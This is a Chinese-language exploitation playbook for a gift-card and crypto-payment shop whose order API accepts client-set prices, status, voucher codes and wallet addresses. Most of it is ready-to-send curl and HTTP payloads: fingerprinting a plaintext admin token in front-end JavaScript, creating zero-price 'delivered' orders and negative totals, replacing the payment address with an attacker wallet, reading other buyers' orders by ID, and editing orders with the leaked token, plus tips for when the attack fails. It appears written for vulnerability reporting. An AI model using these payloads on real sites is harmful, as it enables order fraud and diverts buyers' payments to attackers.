# 礼品卡/虚拟卡电商 下单接口信任客户端订单对象（价格 / 状态 / 凭证 / 收款地址）

## 一、指纹与定位

- 目标形态：自研单页礼品卡/虚拟卡电商，PHP 后端返回 JSON，前端为静态 SPA。
- 关键静态件（从首页 `<script src>` 顺着取）：
  - `/assets/js/store.js` —— 下单、汇率换算（`GV_CONFIG.rates`）、钱包地址（`GV_CONFIG.wallets`）
  - `/assets/js/app.js` —— 订单页渲染 `initOrder()`：`status==="delivered"` 时直接渲染 `order.code`；待支付时渲染 `Send exactly <cryptoAmount> <COIN>` + `order.address` + 二维码
  - `/assets/js/config.js` —— `GV_CONFIG`，其中 `adminToken` 为**明文**
- 端点：
  - `POST /api/orders.php`，`action=create|update`
  - `GET /api/orders.php?id=<orderId>` —— 按单号读取（无需 token）
  - `GET /api/orders.php?token=<adminToken>` —— 全量订单列表
  - 前端消费页：`/order.html?order=<orderId>`

打之前先确认真实路径与字段名（换部署可能换名）：

```bash
curl -sk --noproxy '*' https://<HOST>/assets/js/store.js \
  | grep -nE 'orders\.php|GV_CONFIG|adminToken|wallets|rates|cryptoAmount'
curl -sk --noproxy '*' https://<HOST>/assets/js/config.js
```

## 二、前置条件

- 无需账号、无需 token（`create` 动作无鉴权），只需 `Content-Type: application/json`。
- 直连目标：`curl --noproxy '*'`（本机代理会改变状态码，是常见假阴性来源）。
- 若走 update 路线，需要 `/assets/js/config.js` 里明文的 `adminToken`（前端硬编码 = 鉴权等于无保护）。

## 三、复现步骤

### Step 0 基线（区分"读不到"与"不需要读"）

```http
GET /api/orders.php HTTP/1.1
Host: <HOST>
```
→ `403 {"ok":false,"error":"forbidden"}`（列表要 token）

```http
GET /api/orders.php?id=<任意已存在订单号> HTTP/1.1
Host: <HOST>
```
→ `200 {"ok":true,"order":{"id":"...","email":"buyer@...","status":"delivered",...}}`
（按 id 读取不校验归属，他人的单可读 —— 这是同一个信任缺陷的另一面）

### Step 1 造 0 元"已交付"订单（核心判据）

```http
POST /api/orders.php HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"action":"create","order":{"id":"GV-FREECARD","createdAt":"2026-11-09T17:25:00.000Z","status":"delivered","email":"free@example.com","items":[{"id":"psn","name":"PlayStation Store","denom":100,"qty":1,"price":0,"lineTotal":0,"faceLabel":"$100","currency":"USD","fx":1}],"subtotal":0,"total":0,"coin":"BTC","cryptoAmount":"0","code":"FREE-CARD-CODE-0001","deliveredAt":"2026-11-09T17:25:00.000Z"}}
```

期望：
```http
HTTP/1.1 201
{"ok":true,"order":{"id":"GV-FREECARD","status":"delivered","total":0,"code":"FREE-CARD-CODE-0001",...}}
```

回读确认持久化：

```http
GET /api/orders.php?id=GV-FREECARD HTTP/1.1
Host: <HOST>
```
→ `200`，`status=delivered / total=0 / code=FREE-CARD-CODE-0001` 原样返回。
浏览器打开 `https://<HOST>/order.html?order=GV-FREECARD` 即渲染该"兑换凭证"。

### Step 2 证明不是单点绕过：负数与极端值照收

```json
{"action":"create","order":{"id":"GV-NEG00001","status":"pending","email":"p3@example.com","items":[{"id":"psn","name":"PlayStation Store","denom":100,"qty":1,"price":-5,"lineTotal":-5}],"subtotal":-5,"discount":0,"total":-5,"coin":"USDT_TRC20","cryptoAmount":"-5"}}
```
→ `201`，回读 `subtotal=-5,total=-5,cryptoAmount="-5"`。

扩展边界（同样被原样接受）：`denom=999999999`、`qty=1e12`、`lineTotal=1e-7`、`discount=99999999`、任意 `promo` 值 —— 说明服务端**没有**任何价格重算/白名单/范围校验。

### Step 3 真实危害：收款地址与应付币额可自填（支付劫持）

```json
{"action":"create","order":{"id":"GV-ADDRSWAP","status":"pending","email":"victim@example.com","items":[{"id":"psn","name":"PlayStation Store","denom":100,"qty":1,"price":103,"lineTotal":103,"faceLabel":"$100","currency":"USD","fx":1}],"subtotal":103,"discount":0,"total":103,"coin":"BTC","coinName":"Bitcoin","network":"Bitcoin","cryptoAmount":"0.00000001","address":"<ATTACKER_WALLET>"}}
```
→ `201`，回读 `total=103 / cryptoAmount=0.00000001 / address=<ATTACKER_WALLET>`。

前端 `app.js initOrder()` 的待支付分支把 `order.cryptoAmount` 与 `order.address` 直接渲染成"Send exactly ..."大字号金额 + 收款地址 + 二维码（`api.qrserver.com` 或本地 QRCode）。正常流程由 `store.js` 用 `GV_CONFIG.rates`/`GV_CONFIG.wallets` 在前端算；服务端既不重算也不与配置比对 → 一张面值 $100、页面显示总价 $103 的订单，实际只需向攻击者钱包付 0.00000001 BTC。

### Step 4 update 路线（需前端明文 token）

```http
POST /api/orders.php HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"action":"update","token":"<ADMIN_TOKEN from /assets/js/config.js>","id":"<既有订单号>","patch":{"total":0,"subtotal":0,"items":[{"id":"psn","name":"PlayStation Store","denom":100,"qty":1,"price":0,"lineTotal":0}]}}
```
→ `200 {"ok":true,"order":{"subtotal":0,"total":0,...}}`，回读已持久化。
可以把**任意既有订单**的金额抹平并置为 `delivered`。

阴性对照（证明 token 门存在但形同虚设）：

```http
POST /api/orders.php  {"action":"update","id":"<既有订单号>","patch":{"status":"delivered"}}
```
→ `403 {"ok":false,"error":"forbidden"}`

## 四、判据（怎么算成立）

1. `create` 返回 `201 ok:true`，且 `GET /api/orders.php?id=<自填id>` **逐字**回显你提交的 `total/subtotal/status/code/address/cryptoAmount` → 服务端零校验。
2. `status:"delivered"` 能被直接写入 → 无状态机（正常应只能由支付回调置位）。
3. `total` 与该单 `cryptoAmount × 汇率`、`address` 与站点钱包配置三者不一致仍被接受 → 无一致性校验。
4. 前端 `order.html?order=<id>` 能渲染出凭证/支付页 → 消费路径闭合。

任一条被服务端修正（例如 total 被重算、status 被强制 pending、code 被清空）→ 该点不成立，只有修正确实的点可上报。

## 五、影响边界（务必写清，避免过度声明）

- **服务端不存在真实凭证库存/发卡逻辑**：`create` 时 `status=delivered` 但不给 `code`，响应里服务端**不会生成任何 code 字段**（实测 `GV-NOCODE01` 无 code）。因此 `code` 完全由客户端提供 —— 本漏洞能"造出 0 元已交付订单 + 展示任意凭证字符串"，但**不是**官方可兑换真卡。
- 真正可交付的危害：
  1. **支付劫持**：把 `address` + `cryptoAmount` 换成攻击者钱包与极小金额，受害者在可信域名页面按"Send exactly"付款即直接打给攻击者；
  2. **0 元/负金额订单落库**：与真实订单混在同一列表（带 adminToken 的列表接口可见），污染对账、可被用于售后/争议；
  3. **状态机绕过**：任意单置 `delivered`，若下游发货/客服流程只认 `status` 字段则可进一步推进；
  4. **订单读取无归属校验**：`?id=` 可跨用户读，带出 email/金额/凭证/收款地址；
  5. **管理 token 前端硬编码**：`/assets/js/config.js` 明文 `adminToken`，使 `update`/列表接口鉴权失效。

## 六、失败时的常见原因

- `404`：真实 API 路径不是 `/api/orders.php` —— 回前端 bundle grep 端点，别猜。
- `403 forbidden` 出现在 `create`：该部署给 create 加了 token/会话门，先去 `config.js`/`localStorage` 找 token，或改用前端正常下单流程抓包。
- `200` 但回读值被改：服务端有重算/白名单，本路线不成立。
- 页面打开空白或不显示 code：`app.js` 只在 `status==="delivered"` 分支渲染 `order.code`；同时检查 `items` 里的 `faceLabel/currency` 字段是否缺失导致渲染报错。
- 全流程无响应/超时：本机代理干扰，改 `curl --noproxy '*'` 直连。